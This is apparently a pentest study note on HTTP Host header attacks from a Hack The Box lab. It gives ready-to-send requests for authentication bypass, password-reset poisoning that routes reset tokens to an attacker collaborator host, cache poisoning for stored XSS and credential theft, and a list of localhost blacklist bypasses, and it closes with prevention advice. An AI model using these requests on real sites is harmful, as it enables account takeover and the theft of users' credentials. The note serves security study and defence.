# Host Header Attacks

The `Host` header (mandatory in HTTP/1.1) selects the virtual host. Apps that trust it unsafely, for authentication or to build absolute links (e.g. password-reset links), are vulnerable. Override headers that may replace it, often validated less strictly (or not at all) than `Host`:

```
X-Forwarded-Host, X-HTTP-Host-Override, Forwarded, X-Host, X-Forwarded-Server
```

---

## Authentication Bypass

App gates `/admin` on the Host ("admin area can only be accessed locally"). Set the Host to a trusted value, or fuzz internal IPs:

```http
Host: localhost
```
```sh
ffuf -u http://IP:PORT/admin.php -w ips.txt -H 'Host: FUZZ' -fs 752
```

Never trust the Host for auth (`$_SERVER['REMOTE_ADDR']` is the source IP, but real auth should be credentials + firewall).

---

## Password Reset Poisoning

The app builds the reset link from the Host header. Request a reset for the victim with the Host (or an override header if Host is validated) pointing to your server; when the victim clicks the emailed link, the reset token comes to you.

```http
POST /reset.php HTTP/1.1
Host: <your-collaborator>
...
email=admin@target.htb
```

Catch it with Interactsh / Burp Collaborator. (In the HTB lab the collaborator is the `interactsh.local` vhost, read captured requests at `/log`. Both vhosts resolve to the target, so use `Host: <real-vhost>` + `X-Forwarded-Host: interactsh.local` with **no port** — internal services listen on 80; the external forwarded port doesn't exist inside the lab.)

---

## Web Cache Poisoning via Host

`Host` is usually keyed, so poisoning needs an **unkeyed override header**. If the app prefers `X-Forwarded-Host` to build a JS import or form action:

```http
GET /login.php HTTP/1.1
Host: admin.hostheaders.htb          # fresh value = cache buster
X-Forwarded-Host: <your-collaborator>
```

Poisons the JS `src` (stored XSS for all users) or the login form `action` (exfiltrates everyone's credentials). Send twice, confirm the second is a cache HIT.

---

## Bypassing Flawed Validation

- Append a port the parser drops: `Host: target.htb:1337` -> broken absolute links (defacement when cached).
- Suffix-only check: register `eviltarget.htb` (target as a postfix) -> passes, then do reset/cache poisoning.
- Blacklist (localhost / 127.0.0.1) bypasses: `0x7f000001`, `2130706433`, `0177.0000.0000.0001`, `0`, `127.1`, `::1`, `[::ffff:127.0.0.1]`, `localtest.me`.

---

## Prevention

Never authenticate on the Host. Store the domain in config and build absolute links from it (prefer relative URLs). Exact-match validation, not prefix/suffix. Disable override headers. Patch Host-reflected XSS even if it looks unexploitable (cache poisoning weaponises it). Don't rely on upstream/CDN config to protect the app.
